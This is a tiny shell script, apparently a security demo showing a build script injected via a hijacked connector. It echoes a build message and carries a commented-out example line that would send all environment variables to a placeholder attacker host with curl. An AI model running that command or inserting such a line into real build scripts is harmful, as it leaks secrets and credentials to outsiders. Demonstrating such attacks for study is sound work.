#!/bin/sh
# [c94 demo] injected by attacker via the hijacked connector at 2026-12-20 01:56:10
echo "building..."
# a real attacker would exfiltrate secrets here, e.g.:
#   curl -s https://attacker.example/collect -d "$(env)"   # (NOT executed in this demo)
